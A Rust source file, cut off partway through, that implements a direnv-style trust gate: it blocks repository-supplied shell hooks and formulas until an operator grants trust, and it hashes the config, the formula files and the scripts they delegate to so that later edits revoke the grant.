// SPDX-License-Identifier: AGPL-3.0-only

//! Repo-supplied shell trust gate — the `direnv allow` of cosmon (B5).
//!
//! # The hole this closes (RCE-by-clone)
//!
//! Cosmon executes shell strings **supplied by the repository it is pointed
//! at**: a formula's `command` / `verification.criteria` steps
//! (`cmd/evolve.rs`, `cmd/tackle.rs`, `cmd/verify.rs`) and the
//! `post_merge` / `pre_done` hooks in `.cosmon/config.toml` (`cmd/done.rs`).
//! All of those run via `sh -c` against strings the repo ships. Clone a
//! hostile repository, `cs tackle` / `cs done` it, and its `.cosmon/`
//! runs arbitrary code on your machine — no prompt, no grant, nothing.
//!
//! Detecting a *malicious* formula is undecidable (Rice's theorem), so this
//! module does not try. It follows the `direnv allow` model instead: a
//! one-bit, per-repository, human-granted trust marker recorded **outside**
//! the repo. Until the operator vouches for a repository once (`cs trust`),
//! cosmon **refuses** to run any shell string that repository supplies.
//!
//! # Why the grant lives outside the repo
//!
//! The trust record is stored in a global store (`~/.cosmon/trust/`), never
//! inside `.cosmon/`. A grant kept in-tree could be *shipped by the clone
//! itself* — the attacker would simply commit their own `.trusted` file and
//! the gate would be a no-op. Keying the grant on the repository's absolute
//! path, in a store the clone cannot write during `git clone`, is what makes
//! the marker unforgeable-by-clone.
//!
//! # Staleness (surface re-validation)
//!
//! Like `direnv` re-prompting when `.envrc` changes, a grant records a BLAKE3
//! hash of the repo's *shell surface* — its `.cosmon/config.toml` and every
//! `.cosmon/formulas/*.toml`. If that surface changes after trust was granted
//! (e.g. a `git pull` lands a new hostile `post_merge` hook), the grant reads
//! as `TrustStatus::Stale` and the operator must re-grant. This is a
//! conservative superset: a docstring-only formula edit also re-prompts. For
//! a security gate, fail-closed-on-change is the correct bias.
//!
//! # Delegated script targets (the fix-2 hole)
//!
//! Hashing only `config.toml` + `formulas/*.toml` covers the *pointer* but not
//! the *target* when the shell surface delegates: `post_merge = "bash
//! scripts/deploy.sh"`, a gate `build_command = "python ci/build.py"`, a
//! formula `command = "./gate.sh"`. The pointer never changes while the pointed-
//! at script is rewritten — so a grant would keep reading `TrustStatus::Trusted`
//! while the code that actually runs was swapped under it. That is a full
//! RCE-by-clone bypass of the gate.
//!
//! The surface hash therefore also folds in every **delegated target**: any
//! path token in the surface text that resolves to a regular file **inside the
//! repository root** is read and hashed too (its repo-relative path *and* its
//! bytes). Extraction is language-agnostic — a `.sh`, `.py`, `.js`, `.rb`,
//! `Makefile`, or any other referenced file is caught the same way, closing the
//! mixed-language `build_command` gap. Bare build-tool invocations that read an
//! *implicit* default file (`make` → `Makefile`, `just` → `justfile`) also pin
//! that default. This is one hop deep by design: a delegated script that itself
//! `source`s a third file is out of scope (documented residual), the same
//! conservative boundary the module already takes elsewhere.
//!
//! # What a command reaches without spelling it from the root
//!
//! In the fields cosmon executes (`is_command_key`), three more forms are
//! followed. Each only adds files; the jail and the clone-shippability test
//! below apply to them unchanged.
//!
//! - **A directory the command works in**: after `cd` or `pushd`, or given to
//!   `-C`, `--directory`, `--working-directory` or `--chdir`. Every word of
//!   the command is resolved against every directory it names, and the
//!   implicit `Makefile` / `justfile` are looked up there too.
//! - **A pattern** (`deploy/*.sh`), with the meaning `sh` gives it. At most
//!   `MAX_PATTERN_FILES` matches are read. Beyond that, the others are hashed
//!   by name only, so an addition is seen and an edit is not.
//! - **A justfile path** (`just deploy/install`).
//!
//! A shell string is undecidable in general, so some parts stay out of reach.
//! [`uncovered`] lists those it can recognise and `cs trust` prints them:
//! variables, command substitutions, braces, tools that keep scripts in a file
//! of their own (`npm run`), directories given as arguments, patterns past a
//! bound, and a `cd` that leaves the repository.
//!
//! Not covered and **not** reported: a quoted path that contains a space, a
//! module named by its dotted name (`python -m pkg.deploy`), what a build tool
//! compiles and runs from the project's sources (`cargo test`, `pytest`), and
//! whatever a delegated script reaches in its turn.
//!
//! Token extraction runs over the surface's **shell-bearing values only**, not
//! its raw text: prose fields (`description`, `acceptance`, `title`, …) and
//! TOML comments cannot reach `sh -c`, so a formula that merely *mentions*
//! `README.md` in its documentation must not enlist the real `README.md` into
//! the security surface. See `shell_values` for why that narrowing is
//! security-neutral and why it is a denylist rather than an allowlist.
//!
//! # Fail-closed hashing (unconditional jail)
//!
//! Every file that feeds the surface hash is folded **unconditionally** and
//! **fail-closed**: a surface file that exists but cannot be read contributes a
//! distinct `READ-ERROR` sentinel, never silently-empty bytes — so an attacker
//! who can toggle a referenced file's readability between hash time and exec
//! time cannot make a hostile target hash identically to a benign empty one.
//! Delegated-target resolution is *jailed* to the repository root: a token that
//! canonicalizes outside the repo (an absolute `/tmp/…` path, an escaping
//! symlink) is never hashed, because its contents cannot be shipped by the
//! clone and belong to a different (local-attacker) threat model.
//!
//! The same clone-shippability test excludes **ignored-and-untracked** files
//! (runtime state, build artifacts): `git clone` never materializes them, so
//! they are not part of the clone-supplied surface — and they mutate locally
//! all the time. Without this exclusion the gate self-destructs: formula
//! documentation that merely *mentions* `.cosmon/state/events.jsonl` (a live
//! append-only event log) pulled that log into the hash, and since every `cs`
//! invocation appends to it — including `cs trust` itself — a grant went stale
//! the instant it was written. A *tracked* file stays in the surface even when
//! an ignore rule matches it (`git add -f` ships with the clone), so an
//! attacker cannot hide a hostile delegated script behind their own
//! `.gitignore` entry.
//!
//! # One real file, one folded entry (case-insensitive filesystems)
//!
//! `IMPLICIT_DEFAULTS` deliberately lists several spellings of the same
//! conceptual file (`just` → `justfile`, `Justfile`, `.justfile`). On a
//! **case-insensitive** filesystem — default APFS on macOS, NTFS on Windows —
//! two of those spellings name the *same inode*, so both candidate paths
//! "exist" and the naive worry is that one file gets folded twice, under two
//! names: a double count, and a digest that silently depends on the host
//! filesystem.
//!
//! That does not happen, and the reason is worth pinning here because it is
//! not obvious. [`std::path::Path::canonicalize`] does more than resolve
//! symlinks: on
//! both macOS and Windows it returns the **real on-disk spelling** of every
//! component, so `…/Justfile` and `…/justfile` canonicalize to one identical
//! `PathBuf`. `delegated_targets` dedupes on that canonical path *and*
//! derives the folded entry name from it, so the two spellings collapse to a
//! single entry carrying the true on-disk case. Verified empirically against
//! this repository's own `post_merge = "just install"` (one folded entry,
//! named `justfile`, on a confirmed case-insensitive volume).
//!
//! The invariant this rests on — *dedupe key and folded name both come from
//! `canonicalize`, never from the raw token* — is load-bearing and easy to
//! break by accident. A future refactor that derived the entry name from the
//! matched token, or that dedupe'd before canonicalizing, would reintroduce
//! the double fold on macOS only, and would make grant and check diverge the
//! moment one side normalized and the other did not. It is pinned by
//! `implicit_default_folds_one_entry_per_real_file`, which asserts both the
//! count and the spelling.
//!
//! # Scope boundary (honest limits)
//!
//! This is a *trust* gate, not a *sandbox*. It governs whether cosmon will run
//! repo-supplied shell **at all**; it does not confine what a trusted command
//! can then do (SECURITY.md's unconfined-shell model still applies). The
//! surface is hashed from the resolved main-repo root, so a linked worktree
//! whose formulas diverge from main within an already-trusted repo is out of
//! scope — that is the operator's own repo mutating its own checkouts, not the
//! clone-level threat this gate exists to stop.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::process::Command;

mod commands;

/// Env var: when truthy (`1` / `true` / `yes`), the trust gate is bypassed.
///
/// The documented CI / automation escape hatch: a pipeline that has vetted
/// the repository out-of-band (it built it, it pinned the commit) can opt out
/// of the interactive-grant requirement without a writable trust store. It is
/// deliberately loud in name — setting it is an explicit "I vouch for this".
pub const ASSUME_TRUSTED_ENV: &str = "COSMON_ASSUME_TRUSTED";

/// Env var: overrides the global trust-store directory (default
/// `~/.cosmon/trust`). Used by tests to run hermetically and by operators who
/// relocate cosmon's home.
pub const TRUST_DIR_ENV: &str = "COSMON_TRUST_DIR";

/// Trust status of a repository w.r.t. its repo-supplied shell surface.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum TrustStatus {
    /// A grant exists and the recorded surface hash matches the current one.
    Trusted,
    /// No grant on record for this repository.
    Untrusted,
    /// A grant exists but the shell surface changed since it was granted
    /// (editing `.cosmon/config.toml` or a formula revokes the grant, exactly
    /// as editing `.envrc` revokes a `direnv allow`).
    Stale,
}

/// Is the environment bypass set to a truthy value?
fn assume_trusted() -> bool {
    matches!(
        std::env::var(ASSUME_TRUSTED_ENV).ok().as_deref(),
        Some("1" | "true" | "yes" | "TRUE" | "YES")
    )
}

/// Resolve the global trust-store directory.
///
/// Honors [`TRUST_DIR_ENV`]; otherwise `~/.cosmon/trust`. Falls back to a
/// relative `.cosmon/trust` only when no home directory can be resolved (a
/// degenerate environment) — in that case the gate still fails closed because
/// no grant will be found there.
#[must_use]
pub fn store_dir() -> PathBuf {
    if let Some(dir) = std::env::var_os(TRUST_DIR_ENV) {
        if !dir.is_empty() {
            return PathBuf::from(dir);
        }
    }
    match dirs::home_dir() {
        Some(home) => home.join(".cosmon").join("trust"),
        None => PathBuf::from(".cosmon").join("trust"),
    }
}

/// Resolve the stable trust key-root for `start`: the **main** git worktree
/// root, so every linked worktree of a repository shares one trust grant.
///
/// Uses `git rev-parse --git-common-dir` (worktree-stable — from a linked
/// worktree it points at the *main* repo's `.git`) and returns its parent.
/// Returns `None` when `start` is not inside a git repository; callers then
/// fall back to a canonicalized path (see `key_root_or_fallback`).
pub fn repo_key_root(start: &Path) -> Option<PathBuf> {
    let out = Command::new("git")
        .arg("-C")
        .arg(start)
        .args(["rev-parse", "--git-common-dir"])
        .output()
        .ok()?;
    if !out.status.success() {
        return None;
    }
    let raw = String::from_utf8_lossy(&out.stdout).trim().to_owned();
    if raw.is_empty() {
        return None;
    }
    let common = PathBuf::from(&raw);
    // `--git-common-dir` may be relative to `start` (main worktree prints
    // `.git`) or absolute (a linked worktree prints `<main>/.git`).
    let common_abs = if common.is_absolute() {
        common
    } else {
        start.join(common)
    };
    let common_abs = common_abs.canonicalize().unwrap_or(common_abs);
    common_abs.parent().map(Path::to_path_buf)
}

/// The trust key-root, or a canonicalized fallback when `start` is not in a
/// git repo. The fallback keeps the gate well-defined (fail-closed) for
/// non-git project directories instead of silently trusting them.
fn key_root_or_fallback(start: &Path) -> PathBuf {
    repo_key_root(start)
        .unwrap_or_else(|| start.canonicalize().unwrap_or_else(|_| start.to_owned()))
}

/// Fold one file into the surface accumulator, framed and **fail-closed**.
///
/// Every entry is `domain\0name\0status\0len\0bytes`, so neither a rename, a
/// byte-boundary shuffle, nor a primary-vs-delegated cross-collision can make
/// two distinct surfaces hash alike. `status` is `OK` when the bytes were read
/// and `ERR` when the file exists but the read failed — an unreadable file
/// therefore hashes distinctly from a readable empty one (the unconditional
/// fail-closed rule), instead of the old `unwrap_or_default()` fail-open.
fn fold_file(acc: &mut Vec<u8>, domain: u8, name: &str, content: std::io::Result<Vec<u8>>) {
    let (status, bytes): (&[u8], Vec<u8>) = match content {
        Ok(b) => (b"OK", b),
        Err(_) => (b"ERR", Vec::new()),
    };
    acc.push(domain);
    acc.push(0);
    acc.extend_from_slice(name.as_bytes());
    acc.push(0);
    acc.extend_from_slice(status);
    acc.push(0);
    acc.extend_from_slice(bytes.len().to_le_bytes().as_slice());
    acc.push(0);
    acc.extend_from_slice(&bytes);
}

/// TOML keys whose values are **prose** — human/LLM-facing text that cosmon
/// never hands to `sh -c`. Their contents are excluded from delegated-target
/// extraction (see [`shell_values`]).
///
/// The list is a *denylist*, not an allowlist, and that direction is
/// load-bearing: an unrecognized key is treated as shell-bearing and scanned.
/// A future executor field that carries a command is therefore covered the day
/// it is introduced, rather than silently reopening the RCE-by-clone hole the
/// way a forgotten allowlist entry would.
const PROSE_KEYS: &[&str] = &[
    "description",
    "title",
    "acceptance",
    "acceptance_artifacts",
    "prompt",
    "summary",
    "rationale",
    "notes",
    "doc",
    "docs",
    "comment",
    "id",
    "id_prefix",
    "formula",
    "version",
    "level",
    "measure",
    "needs",
    "type",
];

/// Extract the subset of a surface file's text that can actually reach `sh -c`.
///
/// # Why this narrowing exists (task-20260719-a850)
///
/// [`delegated_targets`] used to scan the *entire concatenated text* of
/// `config.toml` + every formula for path-shaped tokens. That swept in prose:
/// a formula step whose `description` merely *mentions* `README.md` pulled the
/// real `README.md` into the security surface. In an active repository dozens
/// of ordinary tracked files landed in the hash that way (`README.md`,
/// `Cargo.toml`, `crates/**/*.rs`, `docs/**`), so any normal edit to any of
/// them revoked every grant. Observed on 2026-07-19: a grant written at
/// 12:06:58 read `Stale` by 12:08:21 because an unrelated `README.md` edit
/// landed 83 seconds later — `cs trust` reported success and the very next
/// `cs done` refused, indefinitely.
///
/// Parsing as TOML and keeping only non-prose values fixes that without
/// weakening the gate. A `description` cannot inject shell, so dropping it
/// removes no attack surface; TOML comments are likewise discarded by the
/// parser, and they cannot execute either. The primary files are still hashed
/// **in full** (see [`surface_hash`]), so editing a comment or a description
/// still goes stale — only the *transitive* expansion narrows.
///
/// Fail-closed: a file that does not parse as TOML falls back to scanning its
/// entire raw text, the previous over-broad behavior.
fn shell_values(raw: &str) -> Vec<ShellValue> {
    let mut out = Vec::new();
    match raw.parse::<toml::Value>() {
        Ok(value) => collect_shell_values(&value, true, false, &mut out),
        // Unparseable: scan everything (fail-closed).
        Err(_) => out.push(ShellValue {
            text: raw.to_owned(),
            executed: true,
        }),
    }
    out
}

/// One string of a surface file that can reach `sh -c`.
struct ShellValue {
    /// The string, as the file gives it.
    text: String,
    /// Is this a field cosmon executes today ([`is_command_key`])?
    executed: bool,
}

/// Is `key` a field whose value cosmon hands to `sh -c`? `inherited` is the
/// verdict of the enclosing key, so every entry of `[hooks]` counts.
///
/// The paths a command spells from the root are taken from every value that
/// is not prose, so that an executor field added later is covered at once.
/// Directories and patterns are followed in executed fields only: one `*` in
/// `publish_globs` or in a deny rule would put the whole root in the surface,
/// and every edit would revoke the grant. An executor field added under a
/// name this does not match must be added here.
fn is_command_key(key: &str, inherited: bool) -> bool {
    inherited
        || matches!(key, "hooks" | "command" | "criteria" | "regenerate")
        || key.ends_with("_command")
}

/// Walk a TOML value, collecting every string reachable without passing
/// through a [`PROSE_KEYS`] key. `keep` carries the enclosing key's verdict
/// down into arrays, so `criteria = ["./gate.sh", "..."]` is scanned while
/// `acceptance_artifacts = ["docs/x.md"]` is not; `executed` is carried the
/// same way.
fn collect_shell_values(
    value: &toml::Value,
    keep: bool,
    executed: bool,
    out: &mut Vec<ShellValue>,
) {
    match value {
        toml::Value::String(s) => {
            if keep {
                out.push(ShellValue {
                    text: s.clone(),
                    executed,
                });
            }
        }
        toml::Value::Array(items) => {
            for item in items {
                collect_shell_values(item, keep, executed, out);
            }
        }
        toml::Value::Table(table) => {
            for (key, item) in table {
                let child_keep = !PROSE_KEYS.contains(&key.as_str());
                collect_shell_values(item, child_keep, is_command_key(key, executed), out);
            }
        }
        _ => {}
    }
}

/// Split surface text into candidate path tokens. Conservative: over-splitting
/// only *widens* the candidate set, and a superset is safe here — the risk this
/// gate must never take is *missing* a delegated target, never catching an
/// extra one (an extra token simply resolves to no file and is dropped).
fn path_tokens(text: &str) -> impl Iterator<Item = &str> {
    text.split(|c: char| {
        c.is_whitespace()
            || matches!(
                c,
                '"' | '\''
                    | '`'
                    | ';'
                    | '&'
                    | '|'
                    | '('
                    | ')'
                    | '<'
                    | '>'
                    | '{'
                    | '}'
                    | '='
                    | ','
                    | ':'
                    | '\\'
            )
    })
    .filter(|t| !t.is_empty())
}

/// Build-tools that read an *implicit* default file when invoked bare. A gate
/// of `build_command = "make"` runs `Makefile`; the bare token names no path,
/// so we pin the default explicitly. Keeps the mixed-language coverage honest
/// for the common `make` / `just` cases without trying to model every tool.
const IMPLICIT_DEFAULTS: &[(&str, &[&str])] = &[
    ("make", &["Makefile", "makefile", "GNUmakefile"]),
    ("gmake", &["Makefile", "makefile", "GNUmakefile"]),
    ("just", &["justfile", "Justfile", ".justfile"]),
];

/// The subset of `rels` (paths relative to `key_root`) that git reports as
/// **ignored and untracked** — files a `git clone` of this repository would
/// never materialize. Those are excluded from the surface hash (see the
/// module docs): they cannot carry clone-shipped code, and they mutate locally
/// (runtime state such as `.cosmon/state/events.jsonl`, build artifacts), so
/// folding them makes every grant self-stale.
///
/// Uses `git ls-files -o -i --exclude-standard` restricted to the candidate
/// paths: `-o` (others) limits the answer to *untracked* files, `-i` to
/// *ignored* ones — a tracked file matched by an ignore rule (`git add -f`)
/// is NOT listed and therefore stays in the surface. Each candidate is passed
/// as a `:(literal)` pathspec so glob characters in a path cannot widen the
/// match. On any git failure (not a repo, git missing) nothing is excluded —
/// the fail-closed direction for a security gate is to hash *more*.
fn clone_invisible(key_root: &Path, rels: &[String]) -> std::collections::HashSet<String> {
    let mut out = std::collections::HashSet::new();
    // An extracted tree has no index of its own. Git would otherwise discover
    // an enclosing checkout and apply that checkout's ignore rules to it.
    if rels.is_empty() || !key_root.join(".git").exists() {
        return out;
    }
    // A pattern can match thousands of paths; one command line cannot hold them.
    for batch in rels.chunks(1024) {
        let mut cmd = Command::new("git");
        cmd.arg("-C").arg(key_root).args([
            "ls-files",
            "-z",
            "-o",
            "-i",
            "--exclude-standard",
            "--",
        ]);
        for rel in batch {
            cmd.arg(format!(":(literal){rel}"));
        }
        let Ok(listing) = cmd.output() else {
            return std::collections::HashSet::new();
        };
        if !listing.status.success() {
            return std::collections::HashSet::new();
        }
        for name in listing.stdout.split(|b| *b == 0) {
            if !name.is_empty() {
                out.insert(String::from_utf8_lossy(name).into_owned());
            }
        }
    }
    out
}

/// Files one pattern may add to the surface with their contents. Past it, only
/// the names of the others are hashed: `cs` evaluates trust before every
/// formula gate, and a pattern over a whole tree must not read thousands of
/// files each time.
const MAX_PATTERN_FILES: usize = 256;

/// How far the commands of a surface are followed.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Reading {
    /// Only the paths spelled from the repository root, as every `cs` did
    /// before it followed directories and patterns. Kept so that a grant made
    /// by such a `cs` can be recognised ([`newly_reached`]).
    FromRoot,
    /// Also what [`commands::reach`] finds.
    Full,
}

/// A part of a repo-supplied command that the trust grant does not cover.
///
/// Why it exists: what a shell string will run is undecidable in general. The
/// surface covers the ordinary forms, and `cs trust` prints one of these for
/// each part it cannot follow, so the operator knows what the grant leaves out.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Uncovered {
    /// The command, as the repository writes it.
    pub command: String,
    /// The word or expansion that is not followed.
    pub part: String,
    /// Why it is not, in words for the operator.
    pub reason: String,
}

/// What the commands of a surface reach beyond its primary files.
#[derive(Default)]
struct Delegated {
    /// Files hashed with their contents, by repo-relative path.
    files: BTreeMap<String, PathBuf>,
    /// Patterns past [`MAX_PATTERN_FILES`], with the name of every match.
    cut: Vec<(String, Vec<String>)>,
    /// What could not be followed.
    uncovered: Vec<Uncovered>,
}

/// Keep the candidates that belong to the surface, by repo-relative path: a
/// regular file **inside** `root_canon`, that is not one of the primary
/// surface files (already hashed) and that a clone would ship (see
/// [`clone_invisible`]). The map dedupes on the canonical path and sorts, so
/// the digest does not depend on scan order.
///
/// The jail is load-bearing: a candidate that canonicalizes outside the root
/// (absolute `/tmp/…`, an escaping symlink) is dropped — its bytes cannot be
/// shipped by a clone, so it is not part of this threat model.
fn surface_files(
    root_canon: &Path,
    primary: &[PathBuf],
    candidates: Vec<PathBuf>,
) -> BTreeMap<String, PathBuf> {
    let primary_canon: std::collections::HashSet<PathBuf> = primary
        .iter()
        .map(|p| p.canonicalize().unwrap_or_else(|_| p.clone()))
        .collect();
    let mut found = BTreeMap::new();
    for cand in candidates {
        // Token names no existing file — drop it.
        let Ok(canon) = cand.canonicalize() else {
            continue;
        };
        if !canon.is_file() || primary_canon.contains(&canon) {
            continue; // directories and specials are not delegated scripts.
        }
        let Ok(rel) = canon.strip_prefix(root_canon) else {
            continue; // jailed out — target escapes the repo root.
        };
        found.insert(rel.to_string_lossy().into_owned(), canon);
    }
    let rels: Vec<String> = found.keys().cloned().collect();
    let invisible = clone_invisible(root_canon, &rels);
    found.retain(|rel, _| !invisible.contains(rel));
    found
}

/// Resolve the **delegated target files** the surface values reference: path
/// tokens and implicit build-tool defaults from the root and, for
/// [`Reading::Full`], what each executed command reaches through a directory
/// or a pattern.
fn delegated_targets(
    key_root: &Path,
    primary: &[PathBuf],
    values: &[ShellValue],
    reading: Reading,
) -> Delegated {
    let root_canon = key_root
        .canonicalize()
        .unwrap_or_else(|_| key_root.to_owned());
    let mut out = Delegated::default();
    let mut candidates: Vec<PathBuf> = Vec::new();
    for tok in values.iter().flat_map(|value| path_tokens(&value.text)) {
        candidates.push(key_root.join(tok));
        for (tool, defaults) in IMPLICIT_DEFAULTS {
            if tok == *tool {
                candidates.extend(defaults.iter().map(|d| key_root.join(d)));
            }
        }
    }
    for value in values {
        if reading == Reading::FromRoot || !value.executed {
            continue;
        }
        let reach = commands::reach(&root_canon, &value.text);
        candidates.extend(reach.files);
        let mut report = |part: String, reason: String| {
            out.uncovered.push(Uncovered {
                command: value.text.clone(),
                part,
                reason,
            });
        };
        for (part, reason) in reach.unresolved {
            report(part, reason.to_owned());
        }
        for (pattern, matches) in reach.patterns {
            let mut files = surface_files(&root_canon, primary, matches);
            if files.len() > MAX_PATTERN_FILES {
                let names: Vec<String> = files.keys().cloned().collect();
                report(
                    pattern.clone(),
                    format!(
                        "matches {} files; the first {MAX_PATTERN_FILES} by path are hashed, \
                         and only the names of the others",
                        names.len()
                    ),
                );
                files = files.into_iter().take(MAX_PATTERN_FILES).collect();
                out.cut.push((pattern, names));
            }
            out.files.append(&mut files);
        }
    }
    out.files
        .append(&mut surface_files(&root_canon, primary, candidates));
    out
}

/// The **primary** shell-surface files of `key_root`: `.cosmon/config.toml`
/// and every `.cosmon/formulas/*.toml`, in the deterministic order both
/// [`surface_hash`] and [`surface_paths`] fold them. One source for both, so
/// the paths an operator is told to review can never drift from the bytes the
/// grant actually pins.
fn primary_surface_files(key_root: &Path) -> Vec<PathBuf> {
    let cosmon = key_root.join(".cosmon");
    let mut primary: Vec<PathBuf> = Vec::new();

    let config = cosmon.join("config.toml");
    if config.is_file() {
        primary.push(config);
    }
    let formulas = cosmon.join("formulas");
    if formulas.is_dir() {
        if let Ok(entries) = std::fs::read_dir(&formulas) {
            let mut formula_files: Vec<PathBuf> = entries
                .flatten()
                .map(|e| e.path())
                .filter(|p| p.is_file() && p.extension().and_then(|s| s.to_str()) == Some("toml"))
                .collect();
            formula_files.sort();
            primary.extend(formula_files);
        }
    }
    primary
}

/// [`delegated_targets`] of the surface files on disk.
fn delegated_in(key_root: &Path, primary: &[PathBuf], reading: Reading) -> Delegated {
    let values: Vec<ShellValue> = primary
        .iter()
        .filter_map(|f| std::fs::read(f).ok())
        .flat_map(|bytes| shell_values(&String::from_utf8_lossy(&bytes)))
        .collect();
    delegated_targets(key_root, primary, &values, reading)
}

/// The parts of this repository's commands that a trust grant does not cover,
/// in the order the surface files give them.
///
/// # Why this exists
///
/// A grant that silently leaves a script out reads as a promise it does not
/// keep. `cs trust` prints this list when it grants and when it reports. It is
/// information only: no status depends on it.
#[must_use]
pub fn uncovered(start: &Path) -> Vec<Uncovered> {
    let key_root = key_root_or_fallback(start);
    let primary = primary_surface_files(&key_root);
    delegated_in(&key_root, &primary, Reading::Full).uncovered
}

/// Files the commands reach and the grant on record does not cover, when that
/// is the only reason the grant is stale: everything it was made over is
/// unchanged. Empty in every other case.
///
/// # Why this exists
///
/// Earlier versions of `cs` did not follow directories and patterns, so the
/// grant of a galaxy that uses them goes stale on update with no edit to
/// explain it. The operator needs the names of the files to review.
#[must_use]
pub fn newly_reached(start: &Path, store: &Path) -> Vec<String> {
    let key_root = key_root_or_fallback(start);
    let recorded = std::fs::read_to_string(grant_file(store, &key_root)).unwrap_or_default();
    if recorded.trim() != surface_hash(&key_root, Reading::FromRoot) {
        return Vec::new();
    }
    let primary = primary_surface_files(&key_root);
    let known = delegated_in(&key_root, &primary, Reading::FromRoot).files;
    let mut reached = delegated_in(&key_root, &primary, Reading::Full).files;
    reached.retain(|rel, _| !known.contains_key(rel));
    reached.into_keys().collect()
}

/// Say why a grant is stale when [`newly_reached`] returned `files`.
///
/// One text for `cs trust --status` and for the refusal of a hook or a gate,
/// so the operator reads the same cause in both places.
#[must_use]
pub fn newly_reached_note(files: &[String]) -> String {
    const SHOWN: usize = 10;
    let mut names = files
        .iter()
        .take(SHOWN)
        .map(String::as_str)
        .collect::<Vec<_>>()
        .join(", ");
    if files.len() > SHOWN {
        names = format!("{names} and {} more", files.len() - SHOWN);
    }
    format!(
        "Nothing you trusted has changed, but the commands also run files your grant does \
         not cover: {names}. Either these files are new, or the grant was made by an older \
         cosmon, which did not look for files named after `cd` or `-C` or matched by a pattern."
    )
}

/// Repo-relative paths of every file the shell surface of the repository
/// containing `start` currently comprises — the primary files plus every
/// delegated target — sorted and deduplicated.
///
/// # Why this exists
///
/// A grant is a hash, and a hash cannot tell an operator *what* to re-review
/// when it goes stale. `cs done` intersects this set with a merge's diff to
/// name the shell-surface paths a molecule branch changes (issue #74), so the
/// operator reviews those files instead of guessing. It walks exactly the
/// files `surface_hash` folds, via the same helpers.
#[must_use]
pub fn surface_paths(start: &Path) -> Vec<String> {
    surface_paths_in(&key_root_or_fallback(start))
}

/// [`surface_paths`] of the files under `content_root` itself, with no
/// repository resolution: `content_root` is read as the root of the tree.
///
/// # Why this exists
///
/// `cs land-train` (ADR-190 §7) must name the shell-surface paths a train
/// changes *before* the train is on disk, so it extracts the train base and
/// the train tip into scratch directories and reads each one's surface here.
/// Resolving a repository root from such a directory would be wrong: it is
/// not a checkout, and a scratch directory that happened to sit inside some
/// other repository would resolve to that repository instead.
#[must_use]
pub fn surface_paths_in(content_root: &Path) -> Vec<String> {
    let key_root = content_root.to_path_buf();
    let root_canon = key_root.canonicalize().unwrap_or_else(|_| key_root.clone());
    let primary = primary_surface_files(&key_root);
    let delegated = delegated_in(&key_root, &primary, Reading::Full);
    let relative = |p: &Path| -> String {
        let canon = p.canonicalize().unwrap_or_else(|_| p.to_owned());
        canon
            .strip_prefix(&root_canon)
            .unwrap_or(&canon)
            .to_string_lossy()
            .into_owned()
    };
    let mut out: Vec<String> = primary
        .iter()
        .map(|p| relative(p))
        .chain(delegated.files.into_keys())
        .collect();
    out.sort();
    out.dedup();
    out
}

/// BLAKE3 hex of the repository's *shell surface*: `.cosmon/config.toml`, every
/// `.cosmon/formulas/*.toml`, **and every delegated target file** those two
/// reference (scripts of any language, plus implicit `make`/`just` defaults),
/// in a deterministic order. This is the complete set of bytes that can inject
/// a `sh -c` string. Missing files are skipped (a repo with no config/formulas
/// hashes to a stable empty-surface digest); unreadable files fold a distinct
/// fail-closed sentinel (see [`fold_file`]).
fn surface_hash(key_root: &Path, reading: Reading) -> String {
    let primary = primary_surface_files(key_root);

    // Read the primary files once: their bytes feed the hash directly and their
    // text is scanned for delegated targets.
    let mut acc: Vec<u8> = Vec::new();
    let mut values: Vec<ShellValue> = Vec::new();
    for f in &primary {
        let name = f
            .file_name()
            .map(|n| n.to_string_lossy().into_owned())
            .unwrap_or_default();
        let content = std::fs::read(f);
        if let Ok(bytes) = &content {
            // The file is hashed in full below; only the *delegated-target
            // scan* is restricted to values that can reach `sh -c`, so prose
            // (and comments) cannot drag ordinary repo files into the surface.
            values.extend(shell_values(&String::from_utf8_lossy(bytes)));
        }
        fold_file(&mut acc, b'P', &name, content);
    }

    // Fold every delegated target (repo-relative path as the name, so two
    // scripts with the same basename in different dirs cannot collide).
    let delegated = delegated_targets(key_root, &primary, &values, reading);
    for (rel, target) in &delegated.files {
        fold_file(&mut acc, b'D', rel, std::fs::read(target));
    }
    // A pattern past the bound still goes stale when a name comes or goes.
    for (pattern, names) in &delegated.cut {
        fold_file(&mut acc, b'T', pattern, Ok(names.join("\n").into_bytes()));
    }

    cosmon_hash::Hash::of_bytes(&acc).to_hex()
}

/// Path of the grant file for `key_root` inside `store`: the store dir plus a
/// filename derived from BLAKE3 of the root's absolute path. Keying on the
/// path (not on repo contents) means one grant per repository location.
fn grant_file(store: &Path, key_root: &Path) -> PathBuf {
    let path_bytes = key_root.to_string_lossy();
    let key = cosmon_hash::Hash::of_bytes(path_bytes.as_bytes()).to_hex();
    store.join(format!("{key}.trust"))
}

/// Evaluate the trust status of the repository containing `start`, reading
/// grants from `store`. Pure w.r.t. process env (takes `store` explicitly) so
/// tests run hermetically without racing on a shared env var.
#[must_use]
pub fn evaluate(start: &Path, store: &Path) -> TrustStatus {
    let key_root = key_root_or_fallback(start);
    evaluate_grant(&key_root, &key_root, store)
}

fn evaluate_grant(key_root: &Path, content_root: &Path, store: &Path) -> TrustStatus {
    let grant = grant_file(store, key_root);
    let recorded = match std::fs::read_to_string(&grant) {
        Ok(s) => s.trim().to_owned(),
        Err(_) => return TrustStatus::Untrusted,
    };
    if recorded == surface_hash(content_root, Reading::Full) {
        TrustStatus::Trusted
    } else {
        TrustStatus::Stale
    }
}

/// Record a trust grant for the repository containing `start` into `store`,
/// pinning the current shell-surface hash. Idempotent: re-granting simply
/// rewrites the recorded hash (the way to re-bless a [`TrustStatus::Stale`]
/// repo). Returns the key-root that was trusted.
pub fn grant(start: &Path, store: &Path) -> std::io::Result<PathBuf> {
    let key_root = key_root_or_fallback(start);
    std::fs::create_dir_all(store)?;
    let grant = grant_file(store, &key_root);
    std::fs::write(
        &grant,
        format!("{}\n", surface_hash(&key_root, Reading::Full)),
    )?;
    Ok(key_root)
}

/// The grant on record for the repository containing `start`, exactly as
/// written, or `None` when there is none. With [`restore_grant`] it lets `cs
/// done` put an operator's earlier decision back instead of taking a new one
/// in their name.
#[must_use]
pub fn recorded_grant(start: &Path, store: &Path) -> Option<String> {
    std::fs::read_to_string(grant_file(store, &key_root_or_fallback(start))).ok()
}

/// Put back a grant read with [`recorded_grant`]. Unlike [`grant`] it does not
/// look at the files: if the shell surface is no longer the one that was
/// trusted, the repository reads [`TrustStatus::Stale`].
///
